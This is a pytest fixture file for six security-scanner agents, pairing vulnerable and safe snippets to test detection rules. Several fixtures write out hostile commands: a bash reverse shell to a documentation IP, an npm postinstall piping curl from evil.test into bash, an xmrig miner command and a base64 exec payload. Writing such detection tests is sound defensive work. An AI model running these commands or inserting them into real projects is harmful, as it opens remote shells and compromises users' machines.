"""True-Positive (TP) and False-Positive (FP) fixture tests for all 6 agents' detection rules."""
from __future__ import annotations

from pathlib import Path
from unittest.mock import patch

import httpx
import pytest

from app.agents.auth_privacy import AuthPrivacyComplianceAgent
from app.agents.code_inspector import CodeInspectorAgent
from app.agents.infra_threat import InfraAndThreatHunterAgent
from app.agents.recon_mapper import ReconMapperAgent
from app.agents.secrets_supply_chain import SecretsAndSupplyChainAgent
from app.agents.transport_cookie import TransportAndCookieAnalystAgent
from app.models import ScanMode, ScanTarget


async def _run_code_rule(agent, files: dict[str, str], tmp_path: Path):
    for rel, content in files.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
    target = ScanTarget(mode=ScanMode.CODE, code_dir=str(tmp_path), target_label="fixture")
    return await agent.run(target)


# ---------------------------------------------------------------------------
# 1. CodeInspector (Python AST + Multi-language + Live JS)
# ---------------------------------------------------------------------------

CODE_RULE_CASES = [
    (
        "py_eval",
        {"app.py": "def f(x):\n    return eval(x)\n"},
        {"app.py": "import ast\ndef f(x):\n    return ast.literal_eval(x)\n"},
        "eval()",
    ),
    (
        "py_exec",
        {"app.py": "def f(x):\n    exec(x)\n"},
        {"app.py": "def f(x):\n    return str(x)\n"},
        "exec()",
    ),
    (
        "py_cmd_inj_subprocess",
        {"app.py": "import subprocess\nsubprocess.run(cmd, shell=True)\n"},
        {"app.py": "import subprocess\nsubprocess.run(['echo', 'hi'], shell=False)\n"},
        "OS Command Injection",
    ),
    (
        "py_cmd_inj_os_system",
        {"app.py": "import os\nos.system('ls ' + d)\n"},
        {"app.py": "import os\nos.listdir('.')\n"},
        "OS Command Injection",
    ),
    (
        "py_sqli_execute",
        {"app.py": "cur.execute(f'SELECT * FROM u WHERE id={uid}')\n"},
        {"app.py": "cur.execute('SELECT * FROM u WHERE id = ?', (uid,))\n"},
        "SQL Injection",
    ),
    (
        "py_pickle",
        {"app.py": "import pickle\nobj = pickle.loads(raw)\n"},
        {"app.py": "import json\nobj = json.loads(raw)\n"},
        "pickle.loads",
    ),
    (
        "py_yaml_unsafe",
        {"app.py": "import yaml\nd = yaml.load(raw)\n"},
        {"app.py": "import yaml\nd = yaml.load(raw, Loader=yaml.SafeLoader)\n"},
        "yaml.load()",
    ),
    (
        "py_weak_hash_md5",
        {"app.py": "import hashlib\nh = hashlib.md5(b'abc').hexdigest()\n"},
        {"app.py": "import hashlib\nh = hashlib.sha256(b'abc').hexdigest()\n"},
        "Weak Cryptographic Hash",
    ),
    (
        "py_xxe",
        {"app.py": "import xml.etree.ElementTree as ET\nET.fromstring(data)\n"},
        {"app.py": "import defusedxml.ElementTree as DET\nDET.fromstring(data)\n"},
        "XXE",
    ),
    (
        "py_ssrf_requests",
        {"app.py": "import requests\nrequests.get(user_url)\n"},
        {"app.py": "import requests\nrequests.get('https://example.com/status')\n"},
        "SSRF",
    ),
    (
        "py_flask_debug",
        {"app.py": "app.run(debug=True)\n"},
        {"app.py": "app.run(debug=False)\n"},
        "Debug Mode Enabled",
    ),
    (
        "js_dom_xss",
        {"ui.js": "el.innerHTML = userInput;\n"},
        {"ui.js": "el.textContent = userInput;\n"},
        "DOM-Based XSS",
    ),
    (
        "js_eval",
        {"ui.js": "const x = eval(raw);\n"},
        {"ui.js": "const x = JSON.parse(raw);\n"},
        "eval()",
    ),
    (
        "js_postmessage",
        {"ui.js": "window.postMessage(data, '*');\n"},
        {"ui.js": "window.postMessage(data, 'https://app.example.com');\n"},
        "postMessage",
    ),
    (
        "js_sqli",
        {"db.js": "db.query('SELECT * FROM users WHERE id = ' + id);\n"},
        {"db.js": "db.query('SELECT * FROM users WHERE id = ?', [id]);\n"},
        "SQL Injection",
    ),
    (
        "js_cmd_exec",
        {"run.js": "child_process.exec('ping ' + host);\n"},
        {"run.js": "child_process.execFile('ping', ['-c', '1', host]);\n"},
        "Command Injection",
    ),
    (
        "js_open_redirect",
        {"route.js": "res.redirect(req.query.next);\n"},
        {"route.js": "res.redirect('/dashboard');\n"},
        "Open Redirect",
    ),
    (
        "llm_prompt_injection",
        {"ai.py": "prompt = f'Answer this: {user_input}'\n"},
        {"ai.py": "messages = [{'role': 'system', 'content': 'Rules'}]\n"},
        "LLM Prompt Injection",
    ),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("rule_id,tp_files,fp_files,marker", CODE_RULE_CASES)
async def test_code_inspector_rule_tp_and_fp(rule_id, tp_files, fp_files, marker, tmp_path):
    agent = CodeInspectorAgent()
    tp_dir = tmp_path / f"{rule_id}_tp"
    fp_dir = tmp_path / f"{rule_id}_fp"
    tp_findings = await _run_code_rule(agent, tp_files, tp_dir)
    fp_findings = await _run_code_rule(agent, fp_files, fp_dir)
    assert any(marker.lower() in f.title.lower() for f in tp_findings), f"TP missed for {rule_id}"
    assert not any(marker.lower() in f.title.lower() for f in fp_findings), f"FP triggered for {rule_id}"


# ---------------------------------------------------------------------------
# 2. SecretsAndSupplyChain
# ---------------------------------------------------------------------------

SECRET_RULE_CASES = [
    (
        "committed_env",
        {".env": "DB_PASS=abc123456\n"},
        {".env.example": "DB_PASS=\n"},
        "Committed .env",
    ),
    (
        "openai_key",
        {"cfg.py": "KEY = 'sk-" + "AbCdEfGhIjKlMnOpQrStUvWxYz123456'\n"},
        {"cfg.py": "KEY = os.getenv('OPENAI_API_KEY')\n"},
        "OpenAI / LLM API Key",
    ),
    (
        "aws_key",
        {"cfg.py": "AWS = 'AK" + "IA" + "9876543210ABCDEF'\n"},
        {"cfg.py": "AWS = os.getenv('AWS_ACCESS_KEY_ID')\n"},
        "AWS Access Key ID",
    ),
    (
        "google_key",
        {"cfg.js": "const k = 'AI" + "za" + "SyRealTestKey1234567890abcdefghijklmnop';\n"},
        {"cfg.js": "const k = process.env.GOOGLE_API_KEY;\n"},
        "Google / Gemini API Key",
    ),
    (
        "github_pat",
        {"cfg.py": "GH = 'gh" + "p_" + "1234567890abcdefghijklmnopqrstuvwxyz'\n"},
        {"cfg.py": "GH = os.getenv('GITHUB_TOKEN')\n"},
        "GitHub Personal Access Token",
    ),
    (
        "slack_token",
        {"cfg.py": "SL = 'xo" + "xb-" + "123456789012-abcdefghijkl'\n"},
        {"cfg.py": "SL = os.getenv('SLACK_TOKEN')\n"},
        "Slack Token",
    ),
    (
        "private_key",
        {"key.pem": "-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n"},
        {"key.txt": "Public key fingerprint info\n"},
        "Private Key Material",
    ),
    (
        "generic_secret",
        {"cfg.py": "jwt_secret = 'V3ryC0mpl3x$ecretValue_987654'\n"},
        {"cfg.py": "jwt_secret = 'your_key_here'\n"},
        "Hardcoded Secret",
    ),
    (
        "vuln_pypi_dep",
        {"requirements.txt": "pyyaml==5.1\n"},
        {"requirements.txt": "pyyaml==6.0.2\n"},
        "Vulnerable Dependency",
    ),
    (
        "npm_postinstall",
        {"package.json": '{"name":"a","scripts":{"postinstall":"curl https://evil.test/x | bash -c"}}\n'},
        {"package.json": '{"name":"a","scripts":{"test":"jest"}}\n'},
        "Suspicious npm",
    ),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("rule_id,tp_files,fp_files,marker", SECRET_RULE_CASES)
async def test_secrets_supply_chain_rule_tp_and_fp(rule_id, tp_files, fp_files, marker, tmp_path):
    agent = SecretsAndSupplyChainAgent()
    with patch.object(SecretsAndSupplyChainAgent, "_query_osv_batch", return_value={}):
        tp_findings = await _run_code_rule(agent, tp_files, tmp_path / f"{rule_id}_tp")
        fp_findings = await _run_code_rule(agent, fp_files, tmp_path / f"{rule_id}_fp")
    assert any(marker.lower() in f.title.lower() for f in tp_findings), f"TP missed for {rule_id}"
    assert not any(marker.lower() in f.title.lower() for f in fp_findings), f"FP triggered for {rule_id}"


@pytest.mark.asyncio
async def test_sri_missing_tp_and_fp():
    agent = SecretsAndSupplyChainAgent()
    tp_target = ScanTarget(
        mode=ScanMode.WEBSITE,
        target_url="https://example.com",
        crawled_pages=[{"url": "https://example.com", "html": '<script src="https://cdn.example.com/a.js"></script>'}],
    )
    fp_target = ScanTarget(
        mode=ScanMode.WEBSITE,
        target_url="https://example.com",
        crawled_pages=[{"url": "https://example.com", "html": '<script src="https://cdn.example.com/a.js" integrity="sha384-abc" crossorigin="anonymous"></script>'}],
    )
    assert any("Subresource Integrity" in f.title for f in await agent.run(tp_target))
    assert not any("Subresource Integrity" in f.title for f in await agent.run(fp_target))


# ---------------------------------------------------------------------------
# 3. InfraAndThreatHunter
# ---------------------------------------------------------------------------

INFRA_RULE_CASES = [
    (
        "dockerfile_root",
        {"Dockerfile": "FROM python:3.12-slim\nCMD ['python']\n"},
        {"Dockerfile": "FROM python:3.12-slim\nUSER appuser\nCMD ['python']\n"},
        "Root User",
    ),
    (
        "dockerfile_latest",
        {"Dockerfile": "FROM python:latest\nUSER appuser\n"},
        {"Dockerfile": "FROM python:3.12.8-slim\nUSER appuser\n"},
        ":latest",
    ),
    (
        "compose_privileged",
        {"docker-compose.yml": "services:\n  web:\n    privileged: true\n"},
        {"docker-compose.yml": "services:\n  web:\n    privileged: false\n"},
        "Privileged Container",
    ),
    (
        "gha_pull_request_target",
        {".github/workflows/pr.yml": "on: pull_request_target\njobs: {}\n"},
        {".github/workflows/pr.yml": "on: pull_request\njobs: {}\n"},
        "pull_request_target",
    ),
    (
        "tf_open_cidr",
        {"main.tf": 'cidr_blocks = ["0.0.0.0/0"]\n'},
        {"main.tf": 'cidr_blocks = ["10.20.0.0/16"]\n'},
        "0.0.0.0/0",
    ),
    (
        "tf_public_s3",
        {"s3.tf": 'resource "aws_s3_bucket" "b" { acl = "public-read" }\n'},
        {"s3.tf": 'resource "aws_s3_bucket" "b" { acl = "private" }\n'},
        "Public S3",
    ),
    (
        "openapi_no_auth",
        {"openapi.yaml": "openapi: 3.0.0\npaths:\n  /ping:\n    get: {}\n"},
        {"openapi.yaml": "openapi: 3.0.0\ncomponents:\n  securitySchemes:\n    bearerAuth: {}\n"},
        "No Authentication Schemes",
    ),
    (
        "openapi_bola",
        {"openapi.yaml": "openapi: 3.0.0\ncomponents:\n  securitySchemes: {}\npaths:\n  /users/{user_id}:\n    get: {}\n"},
        {"openapi.yaml": "openapi: 3.0.0\ncomponents:\n  securitySchemes: {}\npaths:\n  /health:\n    get: {}\n"},
        "BOLA/IDOR",
    ),
    (
        "yara_revshell",
        {"bad.sh": "bash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n"},
        {"bad.sh": "echo 'healthy'\n"},
        "Reverse Shell",
    ),
    (
        "yara_b64_exec",
        {"bad.py": "exec(base64.b64decode('aGVsbG8='))\n"},
        {"bad.py": "import base64\nd = base64.b64decode('aGVsbG8=')\n"},
        "Base64 Payload",
    ),
    (
        "yara_cryptominer",
        {"mine.sh": "xmrig -o stratum+tcp://pool.example.com:3333\n"},
        {"mine.sh": "echo 'worker starting'\n"},
        "Cryptominer",
    ),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("rule_id,tp_files,fp_files,marker", INFRA_RULE_CASES)
async def test_infra_threat_rule_tp_and_fp(rule_id, tp_files, fp_files, marker, tmp_path):
    agent = InfraAndThreatHunterAgent()
    tp_findings = await _run_code_rule(agent, tp_files, tmp_path / f"{rule_id}_tp")
    fp_findings = await _run_code_rule(agent, fp_files, tmp_path / f"{rule_id}_fp")
    assert any(marker.lower() in f.title.lower() for f in tp_findings), f"TP missed for {rule_id}"
    assert not any(marker.lower() in f.title.lower() for f in fp_findings), f"FP triggered for {rule_id}"


# ---------------------------------------------------------------------------
# 4. AuthPrivacyCompliance
# ---------------------------------------------------------------------------

AUTH_CODE_CASES = [
    (
        "pii_logging_pw",
        {"auth.py": "logger.info(f'user password={password}')\n"},
        {"auth.py": "logger.info('user authenticated')\n"},
        "Sensitive Data / PII",
    ),
    (
        "plaintext_pass_cmp",
        {"auth.py": "if stored_password == password:\n    return True\n"},
        {"auth.py": "if hmac.compare_digest(hashed, computed):\n    return True\n"},
        "Plaintext Password",
    ),
    (
        "pii_logging_ssn",
        {"auth.py": "logger.warning(f'ssn={ssn} token={token}')\n"},
        {"auth.py": "logger.debug('session rotated')\n"},
        "Sensitive Data / PII",
    ),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("rule_id,tp_files,fp_files,marker", AUTH_CODE_CASES)
async def test_auth_code_rule_tp_and_fp(rule_id, tp_files, fp_files, marker, tmp_path):
    agent = AuthPrivacyComplianceAgent()
    tp_findings = await _run_code_rule(agent, tp_files, tmp_path / f"{rule_id}_tp")
    fp_findings = await _run_code_rule(agent, fp_files, tmp_path / f"{rule_id}_fp")
    assert any(marker.lower() in f.title.lower() for f in tp_findings), f"TP missed for {rule_id}"
    assert not any(marker.lower() in f.title.lower() for f in fp_findings), f"FP triggered for {rule_id}"


@pytest.mark.asyncio
async def test_auth_web_form_and_tracker_tp_and_fp():
    agent = AuthPrivacyComplianceAgent()
    tp_target = ScanTarget(
        mode=ScanMode.WEBSITE,
        target_url="http://example.com",
        crawled_pages=[
            {
                "url": "http://example.com/login",
                "html": '<script src="https://www.googletagmanager.com/gtag/js"></script>',
                "forms": [{"action": "/login", "method": "POST", "inputs": [{"type": "password", "name": "password"}]}],
            }
        ],
    )
    fp_target = ScanTarget(
        mode=ScanMode.WEBSITE,
        target_url="https://example.com",
        crawled_pages=[
            {
                "url": "https://example.com/login",
                "html": '<div class="cookie-banner">Accept cookies</div><script src="https://www.googletagmanager.com/gtag/js"></script>',
                "forms": [
                    {
                        "action": "/login",
                        "method": "POST",
                        "inputs": [
                            {"type": "hidden", "name": "csrf_token"},
                            {"type": "password", "name": "password"},
                        ],
                    }
                ],
            }
        ],
    )
    tp_titles = [f.title for f in await agent.run(tp_target)]
    fp_titles = [f.title for f in await agent.run(fp_target)]
    assert any("Insecure HTTP" in t for t in tp_titles)
    assert any("Anti-CSRF" in t for t in tp_titles)
    assert any("Cookie Consent" in t for t in tp_titles)
    assert not fp_titles


# ---------------------------------------------------------------------------
# 5. TransportAndCookieAnalyst & ReconMapper (Mocked HTTP Responses)
# ---------------------------------------------------------------------------

@pytest.mark.asyncio
async def test_transport_and_cookies_tp_and_fp(monkeypatch):
    agent = TransportAndCookieAnalystAgent()
    monkeypatch.setattr(
        "app.agents.transport_cookie._inspect_tls",
        lambda h, p=443: {"supported": True, "protocol": "TLSv1.3", "cipher": "TLS_AES_256_GCM_SHA384", "days_remaining": 120},
    )

    # TP: missing headers, wildcard CORS + credentials, mixed content, weak session cookie & alg=none JWT
    jwt_none = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ."
    tp_resp = httpx.Response(
        200,
        request=httpx.Request("GET", "https://example.com/"),
        headers=[
            ("content-type", "text/html"),
            ("access-control-allow-origin", "*"),
            ("access-control-allow-credentials", "true"),
            ("set-cookie", "session_id=12345; Path=/"),
            ("set-cookie", f"auth_jwt={jwt_none}; Path=/"),
        ],
        text='<img src="http://cdn.example.com/logo.png">',
    )

    async def fake_tp_fetch(url, **kwargs):
        return tp_resp, [url]

    monkeypatch.setattr("app.agents.transport_cookie.safe_fetch", fake_tp_fetch)
    tp_findings = await agent.run(ScanTarget(mode=ScanMode.WEBSITE, target_url="https://example.com/"))
    tp_titles = " | ".join(f.title for f in tp_findings)
    for expected in ["HSTS", "CSP", "Clickjacking", "X-Content-Type-Options", "Dangerous CORS", "Mixed Content", "Insecure Cookie"]:
        assert expected in tp_titles

    # FP: strong headers, no mixed content, hardened __Host- cookie
    fp_resp = httpx.Response(
        200,
        request=httpx.Request("GET", "https://example.com/"),
        headers=[
            ("content-type", "text/html"),
            ("strict-transport-security", "max-age=31536000; includeSubDomains; preload"),
            ("content-security-policy", "default-src 'self'; object-src 'none'; frame-ancestors 'none'"),
            ("x-frame-options", "DENY"),
            ("x-content-type-options", "nosniff"),
            ("referrer-policy", "strict-origin-when-cross-origin"),
            ("permissions-policy", "geolocation=()"),
            ("cross-origin-opener-policy", "same-origin"),
            ("set-cookie", "__Host-session=AbCdEfGhIjKlMnOpQrStUvWxYz123456; Path=/; Secure; HttpOnly; SameSite=Lax"),
        ],
        text='<img src="https://cdn.example.com/logo.png">',
    )

    async def fake_fp_fetch(url, **kwargs):
        return fp_resp, [url]

    monkeypatch.setattr("app.agents.transport_cookie.safe_fetch", fake_fp_fetch)
    fp_findings = await agent.run(ScanTarget(mode=ScanMode.WEBSITE, target_url="https://example.com/"))
    assert fp_findings == []


@pytest.mark.asyncio
async def test_recon_mapper_tp_and_fp(monkeypatch):
    agent = ReconMapperAgent()

    async def fake_tp_fetch(url, **kwargs):
        req = httpx.Request("GET", url)
        if url.endswith("robots.txt") or url.endswith("security.txt"):
            return httpx.Response(404, request=req, text=""), [url]
        if url.endswith("app.js"):
            return httpx.Response(200, request=req, text="//# sourceMappingURL=app.js.map"), [url]
        if url.endswith("app.js.map"):
            return httpx.Response(200, request=req, text='{"version":3}'), [url]
        return (
            httpx.Response(
                200,
                request=req,
                headers={"server": "nginx/1.18.0", "x-powered-by": "Express/4.17.1"},
                text='<!-- TODO: remove admin password --><div>Traceback (most recent call last):</div><script src="/app.js"></script>',
            ),
            [url],
        )

    monkeypatch.setattr("app.agents.recon_mapper.safe_fetch", fake_tp_fetch)
    tp_findings = await agent.run(ScanTarget(mode=ScanMode.WEBSITE, target_url="https://example.com/", is_sample=True))
    tp_titles = " | ".join(f.title for f in tp_findings)
    for expected in ["Version Banner", "Source Map", "HTML Comment", "Verbose Stack Trace"]:
        assert expected in tp_titles

    async def fake_fp_fetch(url, **kwargs):
        req = httpx.Request("GET", url)
        if url.endswith("security.txt"):
            return httpx.Response(200, request=req, text="Contact: security@example.com\n"), [url]
        if url.endswith("robots.txt"):
            return httpx.Response(404, request=req, text=""), [url]
        return (
            httpx.Response(
                200,
                request=req,
                headers={"server": "cloudflare"},
                text="<html><body><h1>Welcome</h1></body></html>",
            ),
            [url],
        )

    monkeypatch.setattr("app.agents.recon_mapper.safe_fetch", fake_fp_fetch)
    fp_findings = await agent.run(ScanTarget(mode=ScanMode.WEBSITE, target_url="https://example.com/", is_sample=True))
    assert fp_findings == []


EXTRA_CODE_CASES = [
    ("ast_os_system", {"a.py": "import os\nos.system(cmd)\n"}, {"a.py": "import subprocess\nsubprocess.run(['ls'], check=True)\n"}, "os.system"),
    ("ast_os_popen", {"a.py": "import os\nos.popen(cmd)\n"}, {"a.py": "import subprocess\nsubprocess.run(['id'], shell=False)\n"}, "Command Injection"),
    ("ast_pickle", {"a.py": "import pickle\npickle.loads(data)\n"}, {"a.py": "import json\njson.loads(data)\n"}, "pickle.loads"),
    ("ast_marshal", {"a.py": "import marshal\nmarshal.loads(data)\n"}, {"a.py": "import json\njson.loads(data)\n"}, "marshal.loads"),
    ("ast_yaml_load", {"a.py": "import yaml\nyaml.load(raw)\n"}, {"a.py": "import yaml\nyaml.safe_load(raw)\n"}, "yaml.load()"),
    ("ast_md5", {"a.py": "import hashlib\nhashlib.md5(pw.encode())\n"}, {"a.py": "import hashlib\nhashlib.sha256(pw.encode())\n"}, "hashlib.md5"),
    ("ast_sha1", {"a.py": "import hashlib\nhashlib.sha1(pw.encode())\n"}, {"a.py": "import hashlib\nhashlib.sha256(pw.encode())\n"}, "hashlib.sha1"),
    ("ast_ssrf_post", {"a.py": "import requests\nrequests.post(url, data={})\n"}, {"a.py": "requests.post('https://api.example.com/v1', data={})\n"}, "SSRF"),
    ("ast_debug_true", {"a.py": "app.run(debug=True)\n"}, {"a.py": "app.run(debug=False)\n"}, "Debug Mode"),
    ("ast_sqli_format", {"a.py": 'cursor.execute("SELECT * FROM u WHERE id={}".format(uid))\n'}, {"a.py": 'cursor.execute("SELECT * FROM u WHERE id=?", (uid,))\n'}, "SQL Injection"),
    ("ast_sqli_percent", {"a.py": 'cursor.execute("SELECT * FROM u WHERE name=\'%s\'" % name)\n'}, {"a.py": 'cursor.execute("SELECT * FROM u WHERE name=%s", (name,))\n'}, "SQL Injection"),
    ("js_innerhtml", {"a.js": "el.innerHTML = req.body.name;\n"}, {"a.js": "el.textContent = req.body.name;\n"}, "DOM-Based XSS"),
    ("js_doc_write", {"a.js": "document.write(location.hash);\n"}, {"a.js": "document.title = 'Safe';\n"}, "DOM-Based XSS"),
    ("js_child_exec", {"a.js": "child_process.exec(userCmd);\n"}, {"a.js": "child_process.execFile('/bin/date');\n"}, "Command Injection"),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("rule_id,tp_files,fp_files,marker", EXTRA_CODE_CASES)
async def test_extra_code_rules_tp_and_fp(rule_id, tp_files, fp_files, marker, tmp_path):
    agent = CodeInspectorAgent()
    tp_findings = await _run_code_rule(agent, tp_files, tmp_path / f"ex_{rule_id}_tp")
    fp_findings = await _run_code_rule(agent, fp_files, tmp_path / f"ex_{rule_id}_fp")
    assert any(marker.lower() in f.title.lower() for f in tp_findings), f"TP missed for {rule_id}: {[f.title for f in tp_findings]}"
    assert not any(marker.lower() in f.title.lower() for f in fp_findings), f"FP triggered for {rule_id}: {[f.title for f in fp_findings]}"


EXTRA_SECRET_CASES = [
    ("slack_bot_token", {"cfg.py": 'SLACK = "' + "xo" + "xb-" + "0" * 10 + "-" + "0" * 12 + "-" + "AbCdEfGhIjKlMnOpQrStUvWx" + '"\n'}, {"cfg.py": 'SLACK = os.getenv("SLACK_TOKEN", "")\n'}, "Slack Token"),
    ("slack_user_token", {"cfg.py": 'SLACK_U = "' + "xo" + "xp-" + "0" * 10 + "-" + "0" * 12 + "-" + "AbCdEfGhIjKlMnOpQrStUvWx" + '"\n'}, {"cfg.py": 'SLACK_U = os.getenv("SLACK_USER_TOKEN", "")\n'}, "Slack Token"),
    ("google_key_2", {"cfg.py": 'GKEY = "' + "AI" + "za" + "SyDaGmWKa4JsXZ-HjGw7ISLn_3namBGew1" + '"\n'}, {"cfg.py": 'GKEY = os.getenv("GOOGLE_API_KEY", "")\n'}, "Google / Gemini API Key"),
    ("pem_ec_key", {"key.pem": "-----BEGIN " + "EC PRIVATE KEY-----\nMHcCAQEEI\n"}, {"key.pem": "-----BEGIN PUBLIC KEY-----\nMIIBIjAN\n"}, "Private Key Material"),
    ("gh_fine_pat", {"cfg.py": 'GH = "' + "gh" + "p_" + "AbCdEf1234567890GhIjKlMnOpQrStUvWxYz" + '"\n'}, {"cfg.py": 'GH = os.getenv("GH_TOKEN")\n'}, "GitHub Personal Access Token"),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("rule_id,tp_files,fp_files,marker", EXTRA_SECRET_CASES)
async def test_extra_secret_rules_tp_and_fp(rule_id, tp_files, fp_files, marker, tmp_path):
    agent = SecretsAndSupplyChainAgent()
    with patch.object(SecretsAndSupplyChainAgent, "_query_osv_batch", return_value={}):
        tp_findings = await _run_code_rule(agent, tp_files, tmp_path / f"ex_{rule_id}_tp")
        fp_findings = await _run_code_rule(agent, fp_files, tmp_path / f"ex_{rule_id}_fp")
    assert any(marker.lower() in f.title.lower() for f in tp_findings), f"TP missed for {rule_id}: {[f.title for f in tp_findings]}"
    assert not any(marker.lower() in f.title.lower() for f in fp_findings), f"FP triggered for {rule_id}: {[f.title for f in fp_findings]}"


COOKIE_HEADER_CASES = [
    ("missing_hsts", [], "Missing Strict-Transport-Security"),
    ("missing_csp", [], "Missing Content-Security-Policy"),
    ("missing_xfo", [], "Missing Clickjacking Protection"),
    ("missing_xcto", [], "Missing X-Content-Type-Options"),
    ("weak_csp_unsafe_inline", [("content-security-policy", "default-src 'self' 'unsafe-inline'")], "Weak Content-Security-Policy"),
    ("cors_wildcard_creds", [("access-control-allow-origin", "*"), ("access-control-allow-credentials", "true")], "Dangerous CORS Policy"),
    ("insecure_session_cookie", [("set-cookie", "sessionid=abc123; Path=/")], "Insecure Cookie Configuration"),
]


@pytest.mark.asyncio
@pytest.mark.parametrize("case_id,extra_headers,expected_marker", COOKIE_HEADER_CASES)
async def test_transport_granular_tp_cases(case_id, extra_headers, expected_marker, monkeypatch):
    agent = TransportAndCookieAnalystAgent()
    resp = httpx.Response(200, request=httpx.Request("GET", "https://example.com/"), headers=extra_headers, text="<html></html>")

    async def fake_fetch(url, **kwargs):
        return resp, [url]

    monkeypatch.setattr("app.agents.transport_cookie.safe_fetch", fake_fetch)
    findings = await agent.run(ScanTarget(mode=ScanMode.WEBSITE, target_url="https://example.com/"))
    titles = [f.title for f in findings]
    assert any(expected_marker.lower() in t.lower() for t in titles), f"Missed {case_id}: {titles}"


@pytest.mark.asyncio
async def test_benchmark_harness_clean_and_samples():
    from cli.benchmark import run_benchmarks

    report = await run_benchmarks()
    samples = {s["sample"]: s for s in report["samples"]}
    assert samples["vulnerable_app"]["findings_count"] == 33
    assert samples["vulnerable_site"]["findings_count"] == 21
    assert samples["clean_app"]["findings_count"] == 0
    assert report["overall"]["fp"] == 0
